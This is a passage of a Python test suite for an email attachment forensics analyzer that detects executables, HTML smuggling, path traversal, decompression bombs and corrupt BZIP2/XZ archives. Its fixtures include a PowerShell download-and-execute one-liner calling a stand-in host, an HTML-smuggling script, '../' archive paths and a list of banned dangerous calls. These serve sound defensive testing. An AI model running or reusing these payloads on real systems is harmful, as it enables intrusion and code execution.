        self.assertEqual(f["classification"], "suspicious_indicator")

    def test_plain_script_is_observation_only(self):
        f = find(run(("a.js", b"var x = 1;\nconsole.log(x);\n")), "script_content")[0]
        self.assertEqual(f["classification"], "confirmed_observation")
        self.assertEqual(f["severity"], "low")

    def test_scripts_never_executed_flag(self):
        for f in run(("a.vbs", b"WScript.Echo 1"))["findings"]:
            self.assertFalse(f["provenance"]["executed_content"])


class RobustnessTests(unittest.TestCase):
    def test_skipped_attachment_is_gap(self):
        res = AF.analyze(parsed={"attachments": [{"filename": "big.zip", "size": 99, "data": b"", "skipped": "attachment_too_large"}]})
        self.assertEqual(res["status"], "partial")
        self.assertIsNone(res["attachments"][0]["sha256"])
        self.assertEqual(find(res, "attachment_not_inspected")[0]["classification"], "unsupported_inspection")

    def test_oversized_attachment(self):
        with mock.patch.object(AF, "MAX_ATTACH_BYTES", 10):
            res = run(("a.bin", b"x" * 100))
        self.assertEqual(res["status"], "partial")

    def test_one_failure_does_not_stop_others(self):
        real = AF._inspect_bytes
        def boom(cx, data, name, *a, **k):
            if name == "bad.pdf":
                raise RuntimeError("x")
            return real(cx, data, name, *a, **k)
        with mock.patch.object(AF, "_inspect_bytes", side_effect=boom):
            res = run(("bad.pdf", PDF_PLAIN), ("ok.exe", PE))
        self.assertEqual([a["status"] for a in res["attachments"]][0], "failed")
        self.assertIn("executable_content", subtypes(res))
        self.assertEqual(res["status"], "partial")

    def test_garbage_input_never_raises(self):
        for p in ({"attachments": "bad"}, {"attachments": [None, 1, {"filename": None, "data": "str"}]}, "x", None):
            self.assertIn(AF.analyze(raw=b"\xff\x00", parsed=p)["status"], ("ok", "partial", "failed", "not_applicable"))

    def test_attachment_limit(self):
        with mock.patch.object(AF, "MAX_ATTACHMENTS", 2):
            res = run(*[("f%d.txt" % i, b"text here\n" * 5) for i in range(5)])
        self.assertIn("attachment_limit", res["limits_hit"])
        self.assertEqual(res["status"], "partial")

    def test_findings_cap(self):
        with mock.patch.object(AF, "MAX_FINDINGS", 2):
            res = run(*[("a%d.pdf" % i, PE) for i in range(5)])
        self.assertEqual(len(res["findings"]), 2)
        self.assertIn("findings_limit", res["limits_hit"])

    def test_deterministic_ids(self):
        a, b = run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")]))), run(("x.pdf", PE), ("y.zip", make_zip([("../a", b"x")])))
        self.assertEqual([(f["evidence_id"], f["subtype"]) for f in a["findings"]], [(f["evidence_id"], f["subtype"]) for f in b["findings"]])
        self.assertEqual([f["evidence_id"] for f in a["findings"]], ["AF%d" % i for i in range(1, len(a["findings"]) + 1)])


class EvidenceReportIntegrationTests(unittest.TestCase):
    def setUp(self):
        self.res = run(("invoice.pdf", PE), ("e.zip", b"PK\x03\x04" + b"junk" * 10))

    def test_finding_structure(self):
        for f in self.res["findings"]:
            for k in ("evidence_id", "category", "classification", "severity", "confidence", "attachment", "observed", "inferred", "explanation", "observed_utc", "provenance", "limitations"):
                self.assertIn(k, f)
            self.assertIn(f["classification"], ("confirmed_observation", "suspicious_indicator", "unsupported_inspection"))
            self.assertFalse(f["provenance"]["extracted_to_disk"])
        self.assertEqual(self.res["findings"][0]["attachment"]["sha256"], hashlib.sha256(PE).hexdigest())

    def test_report(self):
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": self.res}))
        self.assertIn("Attachment forensics (Phase 8.4)", md)
        self.assertIn("Incomplete", md)
        self.assertEqual(report.attachment_forensics_md({}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": {"status": "not_applicable"}}), [])
        self.assertEqual(report.attachment_forensics_md({"attachment_forensics": "junk"}), [])

    def test_report_escaping(self):
        res = run(("a|b`c.exe", PE))
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": res}))
        self.assertNotIn("a|b`c", md)

    def test_failed_state_in_report_and_evidence(self):
        import investigation_agent as ia
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": AF.failure_result("Boom")}))
        self.assertIn("not a clean result", md)
        reg, fnd = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": AF.failure_result("Boom")})
        self.assertTrue([e for e in reg if e["type"] == "AF" and e["status"] == "failed"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])

    def test_evidence_builder_valid_register(self):
        import investigation_agent as ia
        sid = ia.scan_id_for(b"x")
        reg, fnd = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": self.res})
        self.assertTrue([e for e in reg if e["type"] == "AF"])
        self.assertTrue([f for f in fnd if f["kind"] == "suspicious"])
        self.assertTrue([f for f in fnd if f["kind"] == "uncertain"])      # partial -> uncertainty
        self.assertEqual(ia.validate_scan_register({"scan_id": sid, "evidence_register": reg, "scan_findings": fnd}), [])

    def test_af_evidence_is_appended_after_existing_evidence(self):
        import investigation_agent as ia
        base = {"scan_id": ia.scan_id_for(b"x")}
        without, _ = ia.build_scan_evidence(dict(base))
        withaf, _ = ia.build_scan_evidence(dict(base, attachment_forensics=self.res))
        self.assertEqual([e["id"] for e in withaf[:len(without)]], [e["id"] for e in without])
        self.assertTrue(all(e["type"] == "AF" for e in withaf[len(without):]))

    def test_no_evidence_when_absent_or_clean(self):
        import investigation_agent as ia
        for af in (AF.analyze(), run(("n.txt", b"plain text\n" * 5))):
            reg, _ = ia.build_scan_evidence({"scan_id": ia.scan_id_for(b"x"), "attachment_forensics": af})
            self.assertFalse([e for e in reg if e["type"] == "AF"])

    def test_analyzer_integration_and_no_score_change(self):
        import analyzer
        m = EmailMessage()
        m["From"], m["To"], m["Subject"] = "a@example.test", "b@example.test", "s"
        m.set_content("see attached")
        m.add_attachment(PE, maintype="application", subtype="octet-stream", filename="invoice.pdf.exe")
        raw = m.as_bytes()
        a = analyzer.analyze_email(raw, "t.eml")
        self.assertIn("attachment_forensics", a)
        self.assertIn("html_smuggling", a)
        self.assertIn("qr_phishing", a)
        self.assertGreater(a["attachment_forensics"]["finding_count"], 0)
        with mock.patch.object(AF, "analyze", return_value=AF.analyze()):
            b = analyzer.analyze_email(raw, "t.eml")
        self.assertEqual(a["score"], b["score"])

    def test_detector_failure_is_not_clean(self):
        import analyzer
        with mock.patch.object(AF, "_analyze", side_effect=RuntimeError("x")):
            res = analyzer.analyze_email(b"From: a@example.test\r\nSubject: s\r\n\r\nhi", "t.eml")
        self.assertEqual(res["attachment_forensics"]["status"], "failed")


class Phase86BzipXzTests(unittest.TestCase):
    """Phase 8.6 BZIP2/XZ forensics: bounded in-memory decoding, nested inspection, corruption, limits and evidence integration."""
    LONG = b"plain text content\n" * 50
    RND = b"".join(hashlib.sha256(i.to_bytes(2, "big")).digest() for i in range(400))          # incompressible, deterministic
    HTML = b"<script>var d=atob('aGk=');var b=new Blob([d]);var u=URL.createObjectURL(b);var a=document.createElement('a');a.download='x';a.click();</script>"
    KINDS = (("bzip2", ".bz2", bz2.compress), ("xz", ".xz", lzma.compress))

    @staticmethod
    def limit_names(res):
        return [x.split(":")[0] for x in res["limits_hit"]]

    def assertNotClean(self, res):
        self.assertEqual(res["status"], "partial")
        self.assertTrue(res["incomplete"])
        self.assertTrue(res["limits_hit"])

    # ---- identification
    def test_structural_identification(self):
        self.assertEqual(AF.identify(bz2.compress(b"x"), "x.dat")["type"], "bzip2")
        self.assertEqual(AF.identify(lzma.compress(b"x"), "x.dat")["type"], "xz")
        self.assertEqual(AF.identify(b"BZh9", "x.dat")["type"], "bzip2")
        for d in (b"BZh0" + b"\xff" * 40, b"BZh" + b"\xff" * 40, b"\xfd7zXZ\x01" + b"\xff" * 40, b"\xfd7zX" + b"\xff" * 40):
            self.assertNotIn(AF.identify(d, "x.bz2")["type"], ("bzip2", "xz"))
        for ext in (".bz2", ".tbz2", ".tbz", ".xz", ".txz"):
            self.assertEqual(AF.identify(b"hello world\n" * 5, "x" + ext)["type"], "text")      # an extension alone never identifies

    def test_misleading_extensions(self):
        for ext_name in ("report.pdf", "notes.txt", "pic.png"):
            res = run((ext_name, bz2.compress(self.LONG)))
            self.assertEqual(res["attachments"][0]["detected_type"], "bzip2")
            self.assertIn("extension_signature_mismatch", subtypes(res))
            res = run((ext_name, lzma.compress(self.LONG)))
            self.assertEqual(res["attachments"][0]["detected_type"], "xz")
            self.assertIn("extension_signature_mismatch", subtypes(res))
        for name in ("a.bz2", "a.xz", "a.tbz2", "a.txz"):                          # compressed-looking name, plain content: never decompressed
            res = run((name, b"plain text content\n" * 20))
            self.assertEqual(res["attachments"][0]["detected_type"], "text")
            self.assertNotIn("malformed_archive", subtypes(res))
        res = run(("invoice.pdf.bz2", bz2.compress(PE)))                           # inner name is only a hint; content decides
        self.assertTrue(any(f["subtype"] == "executable_content" and f["member_path"] == "invoice.pdf" for f in res["findings"]))
        self.assertIn("extension_signature_mismatch", subtypes(res))

    # ---- valid streams
    def test_valid_text_streams_are_clean(self):
        for kind, ext, comp in self.KINDS:
            res = run(("a.txt" + ext, comp(self.LONG)))
            a = res["attachments"][0]
            self.assertEqual((a["detected_type"], a["status"], res["status"]), (kind, "inspected", "ok"), kind)
            self.assertEqual(res["findings"], [], kind)
            self.assertEqual(res["limits_hit"], [], kind)

    def test_empty_and_small_files(self):
        for kind, ext, comp in self.KINDS:
            for payload in (b"", b"x", b"hello\n"):
                res = run(("s.txt" + ext, comp(payload)))
                self.assertEqual(res["status"], "ok", (kind, payload))
                self.assertEqual(res["findings"], [], (kind, payload))

    # ---- wrapped TAR / ZIP / members
    def test_bzip2_and_xz_tar_members_and_paths(self):
        members = [("../x.txt", b"x"), ("s.vbs", b"WScript.Echo 1"), ("run.exe", PE), ("photo.jpg", PE)]
        for kind, name, comp in (("bzip2", "a.tbz2", bz2.compress), ("bzip2", "a.tar.bz2", bz2.compress), ("xz", "a.txz", lzma.compress), ("xz", "a.tar.xz", lzma.compress)):
            res = run((name, comp(make_tar(members))))
            self.assertEqual(res["attachments"][0]["detected_type"], kind)
            self.assertEqual(res["attachments"][0]["archive"]["inner_type"], "tar")
            self.assertEqual(find(res, "path_traversal")[0]["severity"], "high", name)
            self.assertIn("executable_or_script_members", subtypes(res), name)
            self.assertIn("member_type_or_size_mismatch", subtypes(res), name)
            self.assertTrue(any(f["subtype"] == "executable_content" and f["member_path"] == "a.tar!run.exe" for f in res["findings"]), name)

    def test_nested_zip_and_tar_member_paths(self):
        for kind, ext, comp in self.KINDS:
            res = run(("n.tar" + ext, comp(make_tar([("inner.zip", make_zip([("../x.txt", b"x")]))]))))
            self.assertTrue(any(f["subtype"] == "path_traversal" and f["member_path"] == "n.tar!inner.zip" for f in res["findings"]), kind)
            self.assertEqual(res["attachments"][0]["archive"]["nested_archives"], 1, kind)
            res = run(("z.zip" + ext, comp(make_zip([("../x.txt", b"x")]))))                  # ZIP straight inside the stream
            self.assertTrue(any(f["subtype"] == "path_traversal" and f["member_path"] == "z.zip" for f in res["findings"]), kind)
            inner_tar = make_tar([("deep/../../x.txt", b"x")])
            res = run(("n.tar.bz2" + ext, comp(bz2.compress(inner_tar))))                    # compression layered on compression
            self.assertIn("path_traversal", subtypes(res), kind)
            self.assertGreaterEqual(res["attachments"][0]["archive"]["nested_archives"], 1, kind)

    def test_html_pdf_and_script_members(self):
        pdf = b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (x) >> >> endobj"
        ps = b"powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString('http://x.example.test/a')"
        for kind, ext, comp in self.KINDS:
            res = run(("h.tar" + ext, comp(make_tar([("page.html", self.HTML)]))))
            f = find(res, "html_smuggling_in_member")[0]
            self.assertEqual((f["classification"], f["member_path"]), ("suspicious_indicator", "h.tar!page.html"), kind)
            res = run(("p.html" + ext, comp(self.HTML)))                                      # HTML straight inside the stream
            self.assertEqual(find(res, "html_smuggling_in_member")[0]["member_path"], "p.html", kind)
            res = run(("p.tar" + ext, comp(make_tar([("a.pdf", pdf), ("r.ps1", ps)]))))
            self.assertIn("pdf_active_content", subtypes(res), kind)
            self.assertIn("script_content", subtypes(res), kind)
            res = run(("r.ps1" + ext, comp(ps)))
            self.assertIn("script_content", subtypes(res), kind)

    def test_sparse_tar_inside_wrapper_stays_partial(self):
        for kind, ext, comp in self.KINDS:
            res = run(("s.tar" + ext, comp(make_sparse_tar())))
            self.assertNotClean(res)
            self.assertIn("sparse_member_not_inspected", subtypes(res), kind)

    # ---- truncated / invalid / corrupt / checksum
    def test_truncated_streams_are_not_clean(self):
        for kind, ext, comp in self.KINDS:
            good = comp(self.RND)
            res = run(("t" + ext, good[:len(good) // 2]))
            self.assertNotClean(res)
            self.assertIn("truncated_" + kind, subtypes(res), kind)
            self.assertTrue(any(x.startswith(kind + "_stream_incomplete") for x in res["limits_hit"]), kind)
            self.assertEqual(res["attachments"][0]["status"], "partial", kind)
            res = run(("t.tar" + ext, comp(make_tar([("a.bin", self.RND)]))[:200]))
            self.assertNotClean(res)

    def test_invalid_header_and_corrupt_streams_are_uninspected(self):
        for kind, bad in (("bzip2", b"BZh9" + b"\xff" * 40), ("xz", b"\xfd7zXZ\x00" + b"\xff" * 40)):
            res = run(("c.dat", bad))
            self.assertEqual(res["attachments"][0]["detected_type"], kind)
            self.assertNotClean(res)
            self.assertEqual(res["attachments"][0]["status"], "unsupported", kind)
            self.assertIn("malformed_archive", subtypes(res), kind)
            self.assertTrue(any(x.startswith("unsupported:corrupt_" + kind) for x in res["limits_hit"]), kind)

    @staticmethod
    def break_check(kind, stream):
        """Flip one byte of the stored integrity value only (BZIP2: first block CRC at offset 10; XZ: CRC64 field just before the Index), leaving the data intact."""
        b = bytearray(stream)
        if kind == "bzip2":
            b[10] ^= 0x55
        else:
            index_size = (int.from_bytes(bytes(b[-8:-4]), "little") + 1) * 4
            b[len(b) - 12 - index_size - 8] ^= 0x55
        return bytes(b)

    def test_checksum_failures_are_uninspected_not_recovered(self):
        for kind, ext, comp in self.KINDS:
            res = run(("k" + ext, self.break_check(kind, comp(self.RND))))
            self.assertNotClean(res)
            self.assertEqual(res["attachments"][0]["status"], "unsupported", kind)
            self.assertIn("malformed_archive", subtypes(res), kind)
            self.assertTrue(any(x.startswith("unsupported:corrupt_" + kind) for x in res["limits_hit"]), kind)
            res = run(("k.tar" + ext, self.break_check(kind, comp(make_tar([("../x.txt", b"x"), ("r.exe", PE)])))))      # intact data, bad checksum: members must NOT be reported
            self.assertNotClean(res)
            self.assertNotIn("path_traversal", subtypes(res), kind)
            self.assertNotIn("executable_content", subtypes(res), kind)

    def test_data_corruption_is_never_clean(self):
        for kind, ext, comp in self.KINDS:
            good = bytearray(comp(self.RND))
            good[len(good) // 2] ^= 0x55
            res = run(("k" + ext, bytes(good)))
            self.assertNotClean(res)
            self.assertTrue(subtypes(res) & {"malformed_archive", "truncated_" + kind}, kind)

    # ---- limits
    def test_decoder_output_is_always_bounded(self):
        for kind, _, comp in self.KINDS:
            bomb = comp(b"\0" * (3 * 1024 * 1024))
            out, state, tail = AF._decompress_bounded(kind, bomb, 1000, AF._Budget())
            self.assertEqual((len(out), state, tail), (1000, "over_limit", b""), kind)
            self.assertEqual(AF._decompress_bounded(kind, comp(b"x" * 1000), 1000, AF._Budget())[1:], ("complete", b""), kind)
            self.assertEqual(AF._decompress_bounded(kind, comp(b"x" * 1000), 999, AF._Budget())[1], "over_limit", kind)
        calls = []
        real = bz2.BZ2Decompressor

        class Spy:
            def __init__(self):
                self._d = real()

            def decompress(self, data, max_length=-1):
                calls.append(max_length)
                return self._d.decompress(data, max_length)

            def __getattr__(self, n):
                return getattr(self._d, n)
        with mock.patch.object(AF.bz2, "BZ2Decompressor", Spy):
            AF._decompress_bounded("bzip2", bz2.compress(b"\0" * (3 * 1024 * 1024)), 2 * 1024 * 1024, AF._Budget())
        self.assertTrue(calls)
        self.assertTrue(all(0 < m <= AF._STEP for m in calls))

    def test_decompression_bomb_ratio_and_output_limit(self):
        for kind, ext, comp in self.KINDS:
            bomb = comp(b"\0" * (3 * 1024 * 1024))
            self.assertIn("suspicious_compression_ratio", subtypes(run(("b" + ext, bomb))), kind)
            with mock.patch.object(AF, "MAX_ARCHIVE_DECOMPRESSED", 1024 * 1024):
                res = run(("b" + ext, bomb))
            self.assertNotClean(res)
            self.assertIn("decompression_limit_reached", subtypes(res), kind)
            self.assertTrue(any(x.startswith("archive_decompressed_bytes_limit") for x in res["limits_hit"]), kind)
            huge = comp(b"\0" * (20 * 1024 * 1024))                                          # far above the (patched) per-archive cap
            with mock.patch.object(AF, "MAX_ARCHIVE_DECOMPRESSED", 4 * 1024 * 1024):
                res = run(("h" + ext, huge))
            self.assertNotClean(res)
            self.assertIn("decompression_limit_reached", subtypes(res), kind)
            self.assertEqual(res["attachments"][0]["archive"]["declared_uncompressed_total"], 4 * 1024 * 1024)

    def test_xz_decoder_memory_limit(self):
        with mock.patch.object(AF, "_XZ_MEMLIMIT", 4096):
            res = run(("m.xz", lzma.compress(self.LONG)))
        self.assertNotClean(res)
        self.assertIn("decompression_limit_reached", subtypes(res))
        self.assertNotIn("malformed_archive", subtypes(res))
        self.assertTrue(any(x.startswith("xz_memory_limit") for x in res["limits_hit"]))

    def test_total_decompression_budget(self):
        data = make_tar([("a.bin", b"A" * 1000), ("b.bin", b"B" * 1000), ("c.bin", b"C" * 1000)])
        for kind, ext, comp in self.KINDS:
            with mock.patch.object(AF, "MAX_TOTAL_DECOMPRESS", 1500):
                res = run(("t.tar" + ext, comp(data)))
            self.assertNotClean(res)
            with mock.patch.object(AF, "MAX_TOTAL_DECOMPRESS", 60):                          # outer layer fits, inner payload does not
                res = run(("t.tar" + ext + ext, comp(comp(b"A" * 2000))))
            self.assertNotClean(res)
            self.assertTrue(any(x.startswith("archive_decompressed_bytes_limit") or x.startswith("decompression_budget_limit") for x in res["limits_hit"]), kind)

    def test_depth_and_nesting_limits(self):
        for kind, ext, comp in self.KINDS:
            data = b"x" * 100
            for _ in range(AF.MAX_DEPTH + 2):
                data = comp(data)
            res = run(("d" + ext, data))
            self.assertNotClean(res)
            self.assertTrue(any(x.startswith("archive_depth_limit") for x in res["limits_hit"]), kind)
            with mock.patch.object(AF, "MAX_NESTED", 1):
                res = run(("n" + ext, comp(comp(comp(b"x" * 100)))))
            self.assertNotClean(res)
            self.assertTrue(any(x.startswith("nested_archive_limit") for x in res["limits_hit"]), kind)
        mixed = lzma.compress(bz2.compress(lzma.compress(bz2.compress(lzma.compress(b"x" * 100)))))
        self.assertNotClean(run(("mixed.xz", mixed)))

    def test_time_limit(self):
        for kind, ext, comp in self.KINDS:
            with mock.patch.object(AF, "MAX_SECONDS", -1):
                res = run(("t" + ext, comp(self.LONG)))
            self.assertNotClean(res)
            self.assertTrue(any(x.startswith("attachment_time_limit") for x in res["limits_hit"]), kind)
            b = AF._Budget()
            b.deadline = time.monotonic() - 1
            self.assertEqual(AF._decompress_bounded(kind, comp(self.LONG), 1 << 20, b), (b"", "time_limit", b""))
            b = AF._Budget()
            b.expired = mock.Mock(side_effect=[False, True])                                 # deadline passes between decoder steps of one stream
            out, state, _ = AF._decompress_bounded(kind, comp(b"\0" * (3 * 1024 * 1024)), 8 * 1024 * 1024, b)
            self.assertEqual((out, state), (b"", "time_limit"), kind)

    def test_deadline_is_checked_per_input_slice_not_per_stream(self):
        """A large, output-light stream used to be fed to the decoder in one call, so the wall-clock budget could be overrun by a single call."""
        big = b"".join(hashlib.sha256(i.to_bytes(4, "big")).digest() for i in range(10000))      # ~320 KB, incompressible
        for kind, ext, comp in self.KINDS:
            data = comp(big)
            self.assertGreater(len(data), 4 * AF._IN_STEP)
            sizes = []
            real_cls = bz2.BZ2Decompressor if kind == "bzip2" else lzma.LZMADecompressor

            class Spy:
                def __init__(self, *a, **k):
                    self._d = real_cls(*a, **k)

                def decompress(self, data, max_length=-1):
                    sizes.append((len(data), max_length))
                    return self._d.decompress(data, max_length)

                def __getattr__(self, n):
                    return getattr(self._d, n)
            b = AF._Budget()
            b.expired = mock.Mock(return_value=False)
            target = (AF.bz2, "BZ2Decompressor") if kind == "bzip2" else (AF.lzma, "LZMADecompressor")
            with mock.patch.object(target[0], target[1], Spy):
                out, state, tail = AF._decompress_bounded(kind, data, 8 * 1024 * 1024, b)
            self.assertEqual((out, state, tail), (big, "complete", b""), kind)
            self.assertTrue(all(n <= AF._IN_STEP and 0 < m <= AF._STEP for n, m in sizes), (kind, sizes[:3]))
            self.assertGreaterEqual(b.expired.call_count, len(data) // AF._IN_STEP, kind)
            b = AF._Budget()
            b.expired = mock.Mock(side_effect=[False, False, True])                            # deadline passes after the second slice of input
            self.assertEqual(AF._decompress_bounded(kind, data, 8 * 1024 * 1024, b), (b"", "time_limit", b""), kind)

    # ---- trailing bytes / concatenated streams
    def test_trailing_bytes_are_reported_and_partial(self):
        for kind, ext, comp in self.KINDS:
            res = run(("t" + ext, comp(self.LONG) + b"junk-appended"))
            self.assertNotClean(res)
            f = find(res, kind + "_trailing_data")[0]
            self.assertEqual(f["observed"]["trailing_bytes"], len(b"junk-appended"))
            self.assertFalse(f["observed"]["next_stream_header"])
            self.assertTrue(any(x.startswith(kind + "_trailing_data_not_inspected") for x in res["limits_hit"]), kind)
            self.assertNotIn(kind + "_concatenated_stream", subtypes(res))

    def test_concatenated_streams_are_reported_not_inspected(self):
        for kind, ext, comp in self.KINDS:
            res = run(("c" + ext, comp(self.LONG) + comp(PE)))
            self.assertNotClean(res)
            self.assertTrue(find(res, kind + "_concatenated_stream")[0]["observed"]["next_stream_header"], kind)
            self.assertTrue(any(x.startswith(kind + "_concatenated_stream_not_inspected") for x in res["limits_hit"]), kind)
            self.assertNotIn("executable_content", subtypes(res))                              # the second stream was not decompressed

    # ---- evidence integration and compatibility
    def test_evidence_builder_integration(self):
        import investigation_agent as ia
        sid = ia.scan_id_for(b"x")
        res = run(("a.tbz2", bz2.compress(make_tar([("../x.exe", PE)]))))
        reg, fnd = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": res})
        self.assertTrue([e for e in reg if e["type"] == "AF"])
        self.assertEqual(ia.validate_scan_register({"scan_id": sid, "evidence_register": reg, "scan_findings": fnd}), [])
        self.assertEqual([f["evidence_id"] for f in res["findings"]], ["AF%d" % n for n in range(1, len(res["findings"]) + 1)])
        for kind, ext, comp in self.KINDS:
            good = comp(self.RND)
            part = run(("t" + ext, good[:len(good) // 2]))
            reg, fnd = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": part})
            self.assertTrue([f for f in fnd if f["kind"] == "uncertain"], kind)                # incomplete inspection becomes uncertainty, never clean
            self.assertEqual(ia.validate_scan_register({"scan_id": sid, "evidence_register": reg, "scan_findings": fnd}), [])
            clean = run(("a.txt" + ext, comp(self.LONG)))
            reg, _ = ia.build_scan_evidence({"scan_id": sid, "attachment_forensics": clean})
            self.assertFalse([e for e in reg if e["type"] == "AF"], kind)
        md = "\n".join(report.attachment_forensics_md({"attachment_forensics": res}))
        self.assertIn("path_traversal", md)

    def test_deterministic_ids_and_phase_85_behaviour_unchanged(self):
        a = run(("a.tar.bz2", bz2.compress(make_tar([("../x.txt", b"x")]))))
        b = run(("a.tar.bz2", bz2.compress(make_tar([("../x.txt", b"x")]))))
        self.assertEqual([(f["evidence_id"], f["subtype"], f["member_path"]) for f in a["findings"]], [(f["evidence_id"], f["subtype"], f["member_path"]) for f in b["findings"]])
        res = run(("a.tgz", gzip.compress(make_tar([("../x.txt", b"x")]))))
        self.assertIn("path_traversal", subtypes(res))
        self.assertEqual(run(("c.tar", make_tar([("a.txt", b"hello world\n" * 5)])))["status"], "ok")
        self.assertEqual(run(("g.txt.gz", gzip.compress(self.LONG)))["status"], "ok")

    # ---- static / no side effects
    def test_no_extraction_execution_network_or_writes(self):
        real_open = builtins.open

        def no_write_open(file, mode="r", *a, **k):
            if any(c in str(mode) for c in "wax+"):
                raise AssertionError("filesystem write attempted")
            return real_open(file, mode, *a, **k)
        data = [("a.tar.bz2", bz2.compress(make_tar([("../x.txt", b"x"), ("r.exe", PE)]))), ("a.tar.xz", lzma.compress(make_tar([("../x.txt", b"x"), ("r.exe", PE)]))),
                ("z.zip.xz", lzma.compress(make_zip([("a.txt", b"x")]))), ("c.bz2", bz2.compress(self.LONG) + bz2.compress(self.LONG))]
        with mock.patch.object(tarfile.TarFile, "extract", side_effect=AssertionError("extract")), mock.patch.object(tarfile.TarFile, "extractfile", side_effect=AssertionError("extractfile")), \
                mock.patch.object(tarfile.TarFile, "extractall", side_effect=AssertionError("extractall")), mock.patch.object(zipfile.ZipFile, "extractall", side_effect=AssertionError("extractall")), \
                mock.patch.object(zipfile.ZipFile, "extract", side_effect=AssertionError("extract")), mock.patch.object(socket.socket, "connect", side_effect=AssertionError("network")), \
                mock.patch.object(builtins, "open", no_write_open), mock.patch.object(bz2, "open", side_effect=AssertionError("bz2.open")), mock.patch.object(lzma, "open", side_effect=AssertionError("lzma.open")):
            for name, d in data:
                res = run((name, d))
                for f in res["findings"]:
                    self.assertFalse(f["provenance"]["extracted_to_disk"])
                    self.assertFalse(f["provenance"]["executed_content"])
                    self.assertFalse(f["provenance"]["network_used"])

    def test_source_uses_only_bounded_stdlib_decoders(self):
        src = open(AF.__file__, encoding="utf-8").read()
        for bad in ("bz2.decompress(", "lzma.decompress(", "BZ2File", "LZMAFile", "bz2.open(", "lzma.open("):
            self.assertNotIn(bad, src, bad)


class SourceSafetyTests(unittest.TestCase):
    def test_no_dangerous_calls(self):
        src = open(AF.__file__, encoding="utf-8").read()
        for bad in ("subprocess", "os.system", "webbrowser", "urlopen", "requests", "socket", "tempfile", "extractall", "eval(", "exec("):
            self.assertNotIn(bad, src.replace("urlsplit", ""), bad)


if __name__ == "__main__":
    unittest.main()
